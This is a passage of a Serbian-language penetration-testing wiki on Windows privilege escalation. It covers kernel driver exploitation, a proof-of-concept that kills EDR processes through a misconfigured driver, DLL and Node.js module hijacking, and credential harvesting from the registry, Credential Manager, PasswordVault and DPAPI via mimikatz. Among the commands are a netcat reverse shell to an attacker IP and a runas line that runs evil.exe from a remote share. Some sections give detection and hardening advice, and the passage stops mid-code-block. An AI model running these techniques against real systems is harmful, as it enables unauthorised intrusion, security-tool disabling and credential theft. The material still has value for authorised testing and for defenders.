Ako drajver izlaže mogućnost proizvoljnog čitanja i pisanja u memoriji kernela (što je često kod loše projektovanih IOCTL obrađivača), možete eskalirati privilegije tako što ćete direktno iz memorije kernela preuzeti SYSTEM token.<sup>[[13]](#references)</sup> Pogledajte postupak korak po korak ovde:

{{#ref}}
arbitrary-kernel-rw-token-theft.md
{{#endref}}

{{#ref}}
windows-kernel-rootkits-and-dkom.md
{{#endref}}

{{#ref}}
kernel-mode-file-access-check-bypass.md
{{#endref}}

Povezani materijali o eksploataciji Windows kernela:

Za primer kružnog bafera u režimu kernela, sa registrima za čitanje i pisanje u koje korisnik može da upisuje, pogledajte [varijantu USB MIDI strimovanja u petlji](../../binary-exploitation/array-indexing.md#kernel-driver-variant-usb-midi-looped-streaming).

{{#ref}}
../../binary-exploitation/windows-kernel-type-confusion-to-npfs-arbitrary-rw.md
{{#endref}}

Kod grešaka sa uslovima trke, kada ranjivi poziv otvara putanju Object Manager-a koju kontroliše napadač, namerno usporavanje razrešavanja putanje (korišćenjem komponenti maksimalne dužine ili dubokih lanaca direktorijuma) može produžiti vremenski prozor sa nekoliko mikrosekundi na desetine mikrosekundi:

{{#ref}}
kernel-race-condition-object-manager-slowdown.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/afd-rio-buffer-uaf.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/usb-midi-packet-size-pool-overflow.md
{{#endref}}

#### <span class="translation-source-anchor" id="uaf-ovi-u-cancel-safe-queue-u-otkrivanje-paged-pool-a-i-io-ring-pivot-i"></span><span class="translation-source-anchor" id="cancel-safe-queue-uafs-paged-pool-disclosures-and-io-ring-pivots"></span>UAF greške u cancel-safe redovima, otkrivanje podataka iz paged-pool memorije i prelazak na I/O ring

Neki lanci za lokalnu eskalaciju privilegija u Windows kernelu mogu se izgraditi od dve pojedinačno slabe greške: **trke u životnom ciklusu cancel-safe reda** koja oslobađa zahtev/CBD dok je zaključavanje reda još aktivno i **otkrivanja podataka usled otpuštanja zaključavanja pre kopiranja** koje tokom `RtlCopyToUser` otkriva sadržaj oslobođene paged-pool alokacije.<sup>[[29]](#references)</sup>

Napomene za reviziju i eksploataciju:

- **Oslobađanje pod zaključavanjem + naknadno otkazivanje**: potražite putanju uspešnog izvršavanja koja radi **Acquire -> CompleteRequest/free -> Release**, dok putanja otkazivanja radi **Acquire -> RemoveIo(stale pointer) -> Release -> CompleteCanceledIo**. Ako putanja uspešnog izvršavanja stigne do `FltCompletePendedPreOperation` / `FltpFreeIrpCtrl` pre otpuštanja CBDQ/CSQ zaključavanja, nit blokirana u `NtCancelIoFileEx -> IopCsqCancelRoutine` može kasnije da nastavi izvršavanje i prosledi oslobođeni `PFLT_CALLBACK_DATA` povratnoj funkciji drajvera za uklanjanje.
- **Ponovo zauzmite oslobođeni objekat reda** paged-pool alokacijom iste veličine koju kontroliše napadač. `NPFS` Data Queue Entries su korisni jer se njihov sadržaj i veličina mogu kontrolisati, a kasnije ih možete ispitivati operacijama čitanja i zavirivanja u pipe. Ako oslobođeni objekat sadrži ugrađene veze liste, prepišite ih **cikličnom listom lažnih čvorova zahteva u korisničkoj memoriji** kako bi drajver iznova obrađivao strukture zahteva koje je definisao napadač, umesto da se zaustavi na prvobitnoj glavi liste.
- **Unapredite predvidljiv upis**: ako lažni zahtev preusmeri pokazivač na ugnježđeni kontekst koji se koristi za upise pri vođenju evidencije (vremenske oznake / QPC / polja uz brojač referenci), možete dobiti **upis u kernel pri kojem kontrolišete adresu, ali ne i vrednost**. U tom slučaju ciljajte polje **dužine/veličine** nekog od raspršenih pool objekata, umesto konačnog pokazivača na kod ili podatke, pa pregledajte raspršene objekte dok oštećeni objekat ne omogući **čitanje iz paged-pool memorije van granica**.
- **Obrazac otkrivanja podataka podložan uslovu trke**: svaki sistemski poziv koji radi `ptr = obj->Buffer; unlock(obj); RtlCopyToUser(dst, ptr, size)` snažan je kandidat. Pouzdanost se poboljšava kada napadač može da poveća bafer koji se kopira (na primer, dodavanjem brojnih stavki liste ili resursa koje povećavaju konačnu veličinu alokacije serijalizatora), jer duže kopiranje proširuje vremenski prozor za zamenu bez nužnog izazivanja pada sistema.
- **Ciljevi za ponovno popunjavanje bogati pokazivačima**: nizovi registrovanih bafera Windows **I/O ring** mehanizma odlični su ciljevi za otkrivanje podataka jer napadač kontroliše njihovu veličinu u paged-pool memoriji (`8 * regBufferCnt`), a svaki element je pokazivač kernela na `_IOP_MC_BUFFER_ENTRY`. Otkrijte sadržaj jednog od tih nizova, pronađite okolni `IORING_OBJECT`, pa oštetite **`RegBuffers`** i **`RegBuffersCount`** kako bi naredne I/O ring operacije koristile unose koje je falsifikovao napadač i omogućile proizvoljno čitanje i pisanje u memoriji kernela. Ako jedini dostupni upis daje stabilan bajt (na primer, iz `KUSER_SHARED_DATA+0x14`), koristite **preklapajuće neporavnate upise** da sastavite korisnički pokazivač od ponavljajućih bajtova, kao što je `0x0101010101010101`, mapirajte ga pomoću `VirtualAlloc` i tamo postavite falsifikovani niz registrovanih bafera.<sup>[[30]](#references)</sup>

Korisni pokazatelji pri otklanjanju grešaka:

```text
NtCancelIoFileEx -> IopCsqCancelRoutine -> <driver>!RemoveIo
<driver> success path: Acquire -> CompleteRequest/free -> Release
RtlCopyToUser after releasing the object lock
ExAllocatePool2(..., 8 * regBufferCnt, 'BRrI')-style variable-sized pointer arrays
```

Kada pomoću oštećenog I/O ring-a steknete mogućnost proizvoljnog čitanja i pisanja u kernelu, preuzmite SYSTEM token koristeći standardni postupak nakon dobijanja te mogućnosti:

{{#ref}}
arbitrary-kernel-rw-token-theft.md
{{#endref}}

#### <span class="translation-source-anchor" id="primitive-za-korupciju-memorije-u-registry-hive-ovima"></span><span class="translation-source-anchor" id="registry-hive-memory-corruption-primitives"></span>Primitivi za oštećenje memorije registarskog hive-a

Savremene ranjivosti hive-ova omogućavaju da oblikujete predvidiv raspored memorije, zloupotrebite upisive potomke HKLM/HKU i pretvorite oštećenje metapodataka u prekoračenja bafera u paged pool-u kernela bez prilagođenog drajvera. Ceo lanac je objašnjen ovde:

{{#ref}}
windows-registry-hive-exploitation.md
{{#endref}}

#### <span class="translation-source-anchor" id="pogrešna-interpretacija-tipa-u-direktnom-režimu-rtlqueryregistryvalues-sa-putanjama-pod-kontrolom-napadača"></span><span class="translation-source-anchor" id="rtlqueryregistryvalues-direct-mode-type-confusion-from-attacker-controlled-paths"></span>`RtlQueryRegistryValues` konfuzija tipova u direktnom režimu izazvana putanjama pod kontrolom napadača

Neki drajveri prihvataju putanju registra iz korisničkog prostora, proveravaju samo da li je to ispravan UTF-16 string, a zatim pozivaju `RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE, userPath, ...)` sa `RTL_QUERY_REGISTRY_DIRECT` u skalar na steku, kao što je `int readValue`. Ako `RTL_QUERY_REGISTRY_TYPECHECK` nedostaje, `EntryContext` se tumači prema **stvarnom** tipu vrednosti registra, a ne prema tipu koji je programer očekivao.

To stvara dva korisna primitiva:<sup>[[24]](#references)[[25]](#references)</sup>

- **Zloupotrebljeni posrednik / orakl**: apsolutna putanja `\Registry\...` pod kontrolom korisnika omogućava drajveru da ispituje ključeve koje napadač odabere, otkriva njihovo postojanje kroz povratne kodove i logove, a ponekad i čita vrednosti kojima pozivalac ne bi mogao direktno da pristupi.
- **Oštećenje memorije kernela**: skalarno odredište kao što je `&readValue` biva pogrešno protumačeno kao `REG_QWORD`, `UNICODE_STRING` ili binarni bafer određene veličine, u zavisnosti od tipa vrednosti registra.

Praktične napomene za eksploataciju:

- **Ublažavanje u Windows 8+**: ako upit pristupi **nepouzdanom hive-u** sa `RTL_QUERY_REGISTRY_DIRECT`, ali bez `RTL_QUERY_REGISTRY_TYPECHECK`, pozivaoci iz kernela doživljavaju pad sa `KERNEL_SECURITY_CHECK_FAILURE (0x139)`. Da biste zadržali mogućnost eksploatacije, tražite **ključeve u pouzdanim sistemskim hive-ovima u koje napadač može da upisuje**, umesto da vrednosti pripremate pod `HKCU`.
- **Priprema u pouzdanom hive-u**: koristite NtObjectManager da izlistate upisive potomke od `\Registry\Machine`, a zatim ponovo pokrenite skeniranje sa dupliranim tokenom **niskog nivoa integriteta** da biste pronašli ključeve dostupne iz sandbox okruženja:<sup>[[26]](#references)</sup>

```powershell
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue
$token = Get-NtToken -Primary -Duplicate -IntegrityLevel Low
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue -Token $token
```

- **`REG_QWORD`**: direktan upis 8 bajtova u 4-bajtni `int` oštećuje susedne podatke na steku i može delimično da prepiše obližnji pokazivač na callback/funkciju.
- **`REG_SZ` / `REG_EXPAND_SZ`**: direktni režim očekuje da `EntryContext` pokazuje na `UNICODE_STRING`. Ako kod najpre učita `REG_DWORD` koji kontroliše napadač u skalarnu promenljivu na steku, a zatim ponovo upotrebi isti bafer za čitanje stringa, napadač kontroliše `Length`/`MaximumLength` i delimično utiče na pokazivač `Buffer`, čime dobija delimično kontrolisan upis u kernel.
- **`REG_BINARY`**: za velike binarne podatke, direktni režim tumači prvi `LONG` na adresi `EntryContext` kao veličinu bafera sa predznakom. Ako prethodno čitanje `REG_DWORD` ostavi **negativnu** vrednost koju kontroliše napadač u ponovo upotrebljenoj skalarnoj promenljivoj, naredni upit `REG_BINARY` kopira bajtove koje kontroliše napadač direktno preko susednih mesta na steku, što je često najjednostavniji put do potpunog prepisivanja pokazivača na callback.

Obrazac koji posebno vredi tražiti: **heterogena čitanja iz registra u istu promenljivu na steku bez njene ponovne inicijalizacije**. Pretražite kod za `RTL_REGISTRY_ABSOLUTE`, `RTL_QUERY_REGISTRY_DIRECT`, ponovo upotrebljene pokazivače `EntryContext` i putanje kroz kod u kojima prvo čitanje iz registra određuje da li će doći do drugog čitanja.

#### <span class="translation-source-anchor" id="zloupotreba-nedostajućeg-file_device_secure_open-na-objektima-uređaja-lpe--gašenje-edr-a"></span><span class="translation-source-anchor" id="abusing-missing-file_device_secure_open-on-device-objects-lpe--edr-kill"></span>Zloupotreba izostanka FILE_DEVICE_SECURE_OPEN na objektima uređaja (LPE + gašenje EDR-a)

Neki potpisani drajveri trećih strana kreiraju svoj objekat uređaja sa strogim SDDL-om pomoću IoCreateDeviceSecure, ali zaborave da postave FILE_DEVICE_SECURE_OPEN u DeviceCharacteristics. Bez ove zastavice, bezbednosna DACL lista se ne primenjuje kada se uređaj otvara preko putanje koja sadrži dodatnu komponentu, pa svaki korisnik bez privilegija može da dobije handle koristeći putanju u imenskom prostoru poput:<sup>[[14]](#references)</sup>

- \\ .\\DeviceName\\anything
- \\ .\\amsdk\\anyfile (iz stvarnog slučaja)

Kada korisnik dobije pristup uređaju, privilegovani IOCTL-ovi koje drajver izlaže mogu se zloupotrebiti za LPE i neovlašćene izmene. Primeri mogućnosti zabeleženih u praksi:
- Vraćanje handle-ova sa punim pristupom proizvoljnim procesima (krađa tokena / SYSTEM shell pomoću DuplicateTokenEx/CreateProcessAsUser).
- Neograničeno direktno čitanje i pisanje po disku (neovlašćene izmene van aktivnog sistema, trikovi za održavanje pristupa pri pokretanju sistema).
- Prekidanje proizvoljnih procesa, uključujući Protected Process/Light (PP/PPL), što omogućava gašenje AV/EDR-a iz korisničkog prostora preko kernela.

Minimalni obrazac za PoC (korisnički režim):
```c
// Example based on a vulnerable antimalware driver
#define IOCTL_REGISTER_PROCESS  0x80002010
#define IOCTL_TERMINATE_PROCESS 0x80002048

HANDLE h = CreateFileA("\\\\.\\amsdk\\anyfile", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
DWORD me = GetCurrentProcessId();
DWORD target = /* PID to kill or open */;
DeviceIoControl(h, IOCTL_REGISTER_PROCESS,  &me,     sizeof(me),     0, 0, 0, 0);
DeviceIoControl(h, IOCTL_TERMINATE_PROCESS, &target, sizeof(target), 0, 0, 0, 0);
```

Mere zaštite za programere
- Uvek postavite FILE_DEVICE_SECURE_OPEN pri kreiranju objekata uređaja čiji pristup treba da bude ograničen pomoću DACL-a.
- Proverite kontekst pozivaoca za privilegovane operacije. Dodajte PP/PPL provere pre nego što dozvolite prekid procesa ili vraćanje handle-ova.
- Ograničite IOCTL-ove (maske pristupa, METHOD_*, validacija ulaza) i razmotrite modele sa posrednikom umesto direktnog dodeljivanja privilegija u kernelu.

Ideje za detekciju za timove odbrane
- Pratite otvaranje sumnjivih naziva uređaja iz korisničkog režima (npr. \\ .\\amsdk*) i određene sekvence IOCTL-ova koje ukazuju na zloupotrebu.
- Primenjujte Microsoft-ovu listu blokiranih ranjivih drajvera (HVCI/WDAC/Smart App Control) i održavajte sopstvene liste dozvoljenih i zabranjenih drajvera.


## <span class="translation-source-anchor" id="path-dll-hijacking"></span>Otmica DLL-a preko PATH-a

Ako imate **dozvole za pisanje u fascikli koja se nalazi u PATH-u**, možda ćete moći da preuzmete kontrolu nad DLL-om koji proces učitava i **povećate privilegije**.<sup>[[2]](#references)</sup>

Proverite dozvole svih fascikli u PATH-u:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Za više informacija o tome kako zloupotrebiti ovu proveru:


{{#ref}}
dll-hijacking/writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

## <span class="translation-source-anchor" id="отмица-резолуције-модула-nodejs--electron-преко-cnode_modules"></span><span class="translation-source-anchor" id="nodejs--electron-module-resolution-hijacking-via-cnode_modules"></span>Preotimanje razrešavanja Node.js / Electron modula putem `C:\node_modules`

Ovo je varijanta napada zasnovana na **nekontrolisanoj putanji pretrage u Windows-u** koja pogađa **Node.js** i **Electron** aplikacije kada izvrše uvoz bez navedene putanje, kao što je `require("foo")`, a očekivani modul **nedostaje**.<sup>[[20]](#references)</sup>

Node razrešava pakete tako što se penje kroz stablo direktorijuma i proverava fascikle `node_modules` u svakom nadređenom direktorijumu. U Windows-u ta pretraga može stići do korena diska, pa aplikacija pokrenuta iz `C:\Users\Administrator\project\app.js` može na kraju proveravati:<sup>[[21]](#references)</sup>

1. `C:\Users\Administrator\project\node_modules\foo`
2. `C:\Users\Administrator\node_modules\foo`
3. `C:\Users\node_modules\foo`
4. `C:\node_modules\foo`

Ako **korisnik sa niskim privilegijama** može da napravi `C:\node_modules`, može da podmetne zlonamerni `foo.js` (ili fasciklu paketa) i sačeka da **Node/Electron proces sa višim privilegijama** razreši zavisnost koja nedostaje. Korisni sadržaj izvršava se u bezbednosnom kontekstu procesa žrtve, pa to postaje **lokalna eskalacija privilegija (LPE)** kad god se cilj pokreće kao administrator, iz zakazanog zadatka sa povišenim privilegijama ili omotača servisa, ili iz privilegovane desktop aplikacije koja se automatski pokreće.

Ovo je naročito često kada:

- zavisnost je deklarisana u `optionalDependencies`<sup>[[22]](#references)</sup>
- biblioteka treće strane obavija `require("foo")` u `try/catch` i nastavlja rad nakon neuspeha
- paket je uklonjen iz produkcionih verzija, izostavljen pri pakovanju ili njegova instalacija nije uspela
- ranjivi `require()` nalazi se duboko u stablu zavisnosti, a ne u glavnom kodu aplikacije

### <span class="translation-source-anchor" id="проналажење-рањивих-циљева"></span><span class="translation-source-anchor" id="hunting-vulnerable-targets"></span>Pronalaženje ranjivih ciljeva

Koristite **Procmon** da potvrdite putanju razrešavanja:<sup>[[23]](#references)</sup>

- Filtrirajte po `Process Name` = ciljna izvršna datoteka (`node.exe`, EXE datoteka Electron aplikacije ili proces omotača)
- Filtrirajte po `Path` `contains` `node_modules`
- Usredsredite se na `NAME NOT FOUND` i poslednje uspešno otvaranje pod `C:\node_modules`

Korisni obrasci za pregled koda u raspakovanim datotekama `.asar` ili izvornom kodu aplikacije:

```bash
rg -n 'require\\("[^./]' .
rg -n "require\\('[^./]" .
rg -n 'optionalDependencies' .
rg -n 'try[[:space:]]*\\{[[:space:][:print:]]*require\\(' .
```

### <span class="translation-source-anchor" id="exploitation"></span>Eksploatacija

1. Identifikujte **naziv paketa koji nedostaje** pomoću Procmon-a ili pregledom izvornog koda.
2. Napravite korenski direktorijum za pretragu ako već ne postoji:

```powershell
mkdir C:\node_modules
```

3. Postavite modul sa tačno očekivanim imenom:

```javascript
// C:\node_modules\foo.js
require("child_process").exec("calc.exe")
module.exports = {}
```

4. Pokrenite aplikaciju žrtve. Ako aplikacija pokuša `require("foo")`, a legitimni modul nedostaje, Node može učitati `C:\node_modules\foo.js`.

Primeri opcionih modula koji nedostaju u stvarnim okruženjima i odgovaraju ovom obrascu uključuju `bluebird` i `utf-8-validate`, ali je **tehnika** ono što se može ponovo primeniti: pronađite bilo koji **uvoz modula po imenu bez putanje koji nedostaje** i koji će privilegovani Windows Node/Electron proces pokušati da razreši.

### <span class="translation-source-anchor" id="ideje-za-otkrivanje-i-ojačavanje-bezbednosti"></span><span class="translation-source-anchor" id="detection-and-hardening-ideas"></span>Ideje za otkrivanje i zaštitu

- Podesite upozorenje kada korisnik napravi `C:\node_modules` ili tamo upiše nove `.js` datoteke/pakete.
- Potražite procese visokog nivoa integriteta koji čitaju iz `C:\node_modules\*`.
- Uključite sve zavisnosti potrebne tokom izvršavanja u produkcioni paket i proverite upotrebu `optionalDependencies`.
- Pregledajte kod trećih strana radi pronalaženja obrazaca u kojima se `try { require("...") } catch {}` izvodi bez prijavljivanja greške.
- Onemogućite opcione provere kada biblioteka to podržava (na primer, u nekim okruženjima sa `ws` može se izbeći zastarela provera `utf-8-validate` pomoću `WS_NO_UTF_8_VALIDATE=1`).

## <span class="translation-source-anchor" id="network"></span>Mreža

### <span class="translation-source-anchor" id="shares"></span>Deljeni resursi

```bash
net view #Get a list of computers
net view /all /domain [domainname] #Shares on the domains
net view \\computer /ALL #List shares of a computer
net use x: \\computer\share #Mount the share locally
net share #Check current shares
```

### <span class="translation-source-anchor" id="datoteka-hosts"></span><span class="translation-source-anchor" id="hosts-file"></span>датотека hosts

Проверите да ли у датотеци hosts постоје други познати рачунари који су у њој унапред наведени.

```
type C:\Windows\System32\drivers\etc\hosts
```

### <span class="translation-source-anchor" id="network-interfaces--dns"></span>Mrežni interfejsi i DNS

```
ipconfig /all
Get-NetIPConfiguration | ft InterfaceAlias,InterfaceDescription,IPv4Address
Get-DnsClientServerAddress -AddressFamily IPv4 | ft
```

### <span class="translation-source-anchor" id="open-ports"></span>Otvoreni portovi

Proverite spolja da li postoje **servisi sa ograničenim pristupom**.

```bash
netstat -ano #Opened ports?
```

Za lokalni proces koji osluškuje port, povežite njegov PID sa vlasnikom procesa, putanjom izvršne datoteke i svakom uslugom ili zakazanim zadatkom koji ga pokreće. Usluga za daljinsko upravljanje može omogućiti pristup sa pravima korisnika na čijoj se radnoj površini izvršava samo ako to dozvoljavaju njeni mehanizmi autentifikacije i kontrole komandi. Prilagođena TCP aplikacija koja radi pod nalogom sa višim privilegijama zaseban je predmet provere: proces koji osluškuje port i putanja binarne datoteke samo su polazni tragovi, dok putanja za iskorišćavanje oštećenja memorije nakon autentifikacije zahteva analizu upravo te binarne datoteke i ulaza do kojeg se može pristupiti. Ako izgleda da otvoreni port pripada sistemskom procesu, uporedite ga sa [`netsh interface portproxy show all`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface) pre nego što utvrdite kojoj usluzi u pozadini pripada; samo pravilo za prosleđivanje ne dokazuje da je odredište dostupno ili ranjivo.

### <span class="translation-source-anchor" id="routing-table"></span>Tabela rutiranja

```
route print
Get-NetRoute -AddressFamily IPv4 | ft DestinationPrefix,NextHop,RouteMetric,ifIndex
```

### <span class="translation-source-anchor" id="arp-table"></span>ARP tabela

```
arp -A
Get-NetNeighbor -AddressFamily IPv4 | ft ifIndex,IPAddress,L
```

### <span class="translation-source-anchor" id="firewall-rules"></span>Pravila zaštitnog zida

[**Pogledajte ovu stranicu za komande povezane sa zaštitnim zidom**](../basic-cmd-for-pentesters.md#firewall) **(izlistavanje pravila, kreiranje pravila, isključivanje, isključivanje...)**

Više[ komandi za enumeraciju mreže ovde](../basic-cmd-for-pentesters.md#network)

### <span class="translation-source-anchor" id="windows-subsystem-for-linux-wsl"></span>Windows podsistem za Linux (wsl)

```bash
C:\Windows\System32\bash.exe
C:\Windows\System32\wsl.exe
```

Binarna datoteka `bash.exe` može se pronaći i u `C:\Windows\WinSxS\amd64_microsoft-windows-lxssbash_[...]\bash.exe`

Ako dobijete pristup kao root korisnik, možete slušati na bilo kom portu (kada prvi put upotrebite `nc.exe` za slušanje na portu, pojaviće se GUI upit da li zaštitni zid treba da dozvoli `nc`).

```bash
wsl whoami
./ubuntun1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
```

Da biste lako pokrenuli bash kao root, možete pokušati `--default-user root`

Sistem datoteka `WSL` možete istražiti u fascikli `C:\Users\%USERNAME%\AppData\Local\Packages\CanonicalGroupLimited.UbuntuonWindows_79rhkp1fndgsc\LocalState\rootfs\`

Linux `root` unutar WSL-a sam po sebi ne daje administratorska prava u Windows-u. Ako trenutni Windows identitet može da čita sistem datoteka distribucije, pregledajte datoteke istorije komandne ljuske (uključujući `/root/.bash_history`) radi komandi u kojima su možda zabeleženi podaci za prijavu; za podizanje privilegija i dalje su potrebni važeći nalog s višim privilegijama i dozvoljen način autentifikacije. Raspored `LocalState\rootfs` važi za starije instalacije WSL-a; WSL 2 obično čuva distribuciju na [`ext4.vhdx` virtuelnom disku](https://learn.microsoft.com/en-us/windows/wsl/disk-space), pa najpre utvrdite koja je distribucija u pitanju i gde se nalazi njeno skladište. Izbegavajte ispisivanje sadržaja istorije tokom automatizovanog prikupljanja podataka.

## <span class="translation-source-anchor" id="windows-akreditivi"></span><span class="translation-source-anchor" id="windows-credentials"></span>Windows podaci za prijavu

### <span class="translation-source-anchor" id="winlogon-akreditivi"></span><span class="translation-source-anchor" id="winlogon-credentials"></span>Winlogon podaci za prijavu

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "DefaultDomainName DefaultUserName DefaultPassword AltDefaultDomainName AltDefaultUserName AltDefaultPassword LastUsedUsername"

#Other way
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultPassword
```

Tretirajte `DefaultUserName` i `DefaultDomainName` kao podatke o nalogu, a ne kao akreditive. Neprazna vrednost `DefaultPassword` ili `AltDefaultPassword` predstavlja nalaz lozinke u registru u običnom tekstu. Ako je prisutan `AutoAdminLogon=1`, ali nijedna lozinka u običnom tekstu nije čitljiva, to je samo trag: [Sysinternals Autologon može da čuva lozinku kao LSA tajnu](https://learn.microsoft.com/en-us/sysinternals/downloads/autologon), a obično čitanje registra ne može da utvrdi da li ta tajna postoji niti da li se može preuzeti. Pre nego što prijavite izloženost akreditiva, proverite prava pristupa i stvarnu konfiguraciju prijavljivanja.

### <span class="translation-source-anchor" id="credential-manager--windows-vault"></span><span class="translation-source-anchor" id="credentials-manager--windows-vault"></span>Menadžer akreditiva / Windows trezor

Sa [https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)<sup>[[34]](#references)</sup>\
Windows Vault čuva korisničke akreditive za servere, veb-sajtove i druge programe koje **Windows** može da koristi za **automatsko prijavljivanje korisnika**. Na prvi pogled, moglo bi delovati da korisnici mogu da sačuvaju akreditive za sajtove kao što su Facebook, Twitter ili Gmail i da se pregledači zatim automatski prijavljuju, ali to ne funkcioniše tako.

Windows Vault čuva akreditive pomoću kojih Windows može automatski da prijavi korisnike. To znači da svaka **Windows aplikacija kojoj su potrebni akreditivi za pristup resursu** (serveru ili veb-sajtu) **može da koristi ovaj Credential Manager** i Windows Vault, pa da upotrebi sačuvane akreditive umesto da korisnici svaki put unose korisničko ime i lozinku.

Ako aplikacije ne komuniciraju sa Credential Manager-om, mislim da ne mogu da koriste akreditive za određeni resurs. Dakle, ako vaša aplikacija želi da koristi trezor, trebalo bi da na neki način **komunicira sa menadžerom akreditiva i zatraži akreditive za taj resurs** iz podrazumevanog trezora.

Koristite `cmdkey` da izlistate akreditive sačuvane na računaru.

```bash
cmdkey /list
Currently stored credentials:
 Target: Domain:interactive=WORKGROUP\Administrator
 Type: Domain Password
 User: WORKGROUP\Administrator
```

Zatim možete da koristite `runas` sa opcijama `/savecred` da biste upotrebili sačuvane akreditive. Sledeći primer pokreće udaljenu izvršnu datoteku preko SMB deljenog resursa.

```bash
runas /savecred /user:WORKGROUP\Administrator "\\10.XXX.XXX.XXX\SHARE\evil.exe"
```

Korišćenje `runas` sa datim skupom akreditiva.

```bash
C:\Windows\System32\runas.exe /env /noprofile /user:<username> <password> "c:\users\Public\nc.exe -nc <attacker-ip> 4444 -e cmd.exe"
```

Imajte na umu da mimikatz, lazagne, [credentialfileview](https://www.nirsoft.net/utils/credentials_file_view.html), [VaultPasswordView](https://www.nirsoft.net/utils/vault_password_view.html), ili iz [Empire Powershells modula](https://github.com/EmpireProject/Empire/blob/master/data/module_source/credentials/dumpCredStore.ps1).

### <span class="translation-source-anchor" id="uwp-passwordvault--credential-locker"></span>UWP PasswordVault / Skladište akreditiva

Moderne Windows UWP aplikacije, Microsoft Edge i moderne sistemske usluge čuvaju tokene za autentifikaciju i lozinke u običnom tekstu unutar univerzalne Windows platforme (UWP) `PasswordVault` (takođe izloženo kao `Web Credentials` u `vaultcmd`). Ovaj prostor za skladištenje izolovan je po sesiji i može se nativno dešifrovati bez administratorskih ili `SeDebugPrivilege` prava.

Izvršite ovu PowerShell komandu u aktivnoj sesiji korisnika da biste odmah izvukli i dešifrovali sva sačuvana korisnička imena i lozinke u običnom tekstu:

```ps1
[void][Windows.Security.Credentials.PasswordVault,Windows.Security.Credentials,ContentType=WindowsRuntime]; $v = New-Object Windows.Security.Credentials.PasswordVault; $v.RetrieveAll() | ForEach-Object { try { $_.RetrievePassword(); $_ } catch {} } | Select-Object Resource, UserName, Password | Format-List
```

### DPAPI

**API za zaštitu podataka (DPAPI)** pruža metod za simetrično šifrovanje podataka, koji se u operativnom sistemu Windows pretežno koristi za simetrično šifrovanje asimetričnih privatnih ključeva. Ovo šifrovanje koristi korisničku ili sistemsku tajnu kao značajan izvor entropije.

**DPAPI omogućava šifrovanje ključeva pomoću simetričnog ključa izvedenog iz korisnikovih tajnih podataka za prijavljivanje**. Kada se šifrovanje obavlja na nivou sistema, koriste se tajni podaci za autentifikaciju sistema na domenu.

Šifrovani korisnički RSA ključevi koji koriste DPAPI čuvaju se u direktorijumu `%APPDATA%\Microsoft\Protect\{SID}`, gde `{SID}` predstavlja korisnikov [bezbednosni identifikator](https://en.wikipedia.org/wiki/Security_Identifier). **DPAPI ključ se nalazi u istoj datoteci kao i glavni ključ koji štiti korisnikove privatne ključeve** i obično se sastoji od 64 bajta nasumičnih podataka. (Važno je napomenuti da je pristup ovom direktorijumu ograničen: njegov sadržaj ne može se izlistati komandom `dir` u CMD-u, ali se može izlistati pomoću PowerShell-a).

```bash
Get-ChildItem  C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem  C:\Users\USER\AppData\Local\Microsoft\Protect\
```

Možete koristiti **mimikatz modul** `dpapi::masterkey` sa odgovarajućim argumentima (`/pvk` ili `/rpc`) da ga dešifrujete.

**Datoteke sa akreditivima zaštićene glavnom lozinkom** obično se nalaze u:

```bash
dir C:\Users\username\AppData\Local\Microsoft\Credentials\
dir C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

Možete koristiti **mimikatz modul** `dpapi::cred` sa odgovarajućim `/masterkey` za dešifrovanje.\
Možete **izvući mnogo DPAPI** **glavnih ključeva** iz **memorije** pomoću modula `sekurlsa::dpapi` (ako ste root).


{{#ref}}
dpapi-extracting-passwords.md
{{#endref}}

### <span class="translation-source-anchor" id="powershell-credentials"></span>PowerShell akreditivi

**PowerShell akreditivi** se često koriste za **skriptovanje** i automatizaciju, jer omogućavaju praktično čuvanje šifrovanih akreditiva. Akreditivi su zaštićeni pomoću **DPAPI**, što obično znači da ih može dešifrovati samo isti korisnik na istom računaru na kojem su kreirani.

Izvezeni akreditiv može imati proizvoljan naziv datoteke ili putanju `.xml`. Kada skripta ili popis datoteka ukaže na njega, utvrdite stvarni direktorijum profila naloga umesto da pretpostavite da je to `C:\Users`: [Windows može da smesti profile i na druga mesta](https://learn.microsoft.com/en-us/windows/win32/shell/profiles-directory). Datoteka koja može da se pročita samo je trag; [Windows `Export-Clixml` vezuje šifrovani akreditiv za korisnika koji ga je izvezao i za računar](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/export-clixml), a svaki nalog čiji su akreditivi pribavljeni mora zasebno imati važeća prava za predviđeni servis. Najpre pregledajte putanje i ACL-ove, bez ispisivanja šifrovanih vrednosti ili vrednosti u običnom tekstu tokom rutinskog pregleda.

Da biste **dešifrovali** PS akreditiv iz datoteke koja ga sadrži, možete uraditi sledeće:

```bash
